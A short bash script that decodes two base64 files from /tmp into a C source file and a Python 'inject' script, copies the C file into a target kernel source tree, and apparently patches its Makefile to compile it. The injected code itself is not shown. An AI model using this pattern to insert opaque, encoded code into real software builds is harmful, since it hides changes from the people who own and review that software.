#!/bin/bash
set -e
TGT="$1"
[ -d "$TGT" ] || { echo "目标不存在: $TGT"; exit 1; }
base64 -d /tmp/gv.b64 > /tmp/gv.c
base64 -d /tmp/inj.b64 > /tmp/inject.py
cp /tmp/gv.c "$TGT/kernel/gv.c"
cd "$TGT"
python3 /tmp/inject.py
grep -n "gv.o" kernel/Makefile | head -2
wc -l kernel/gv.c
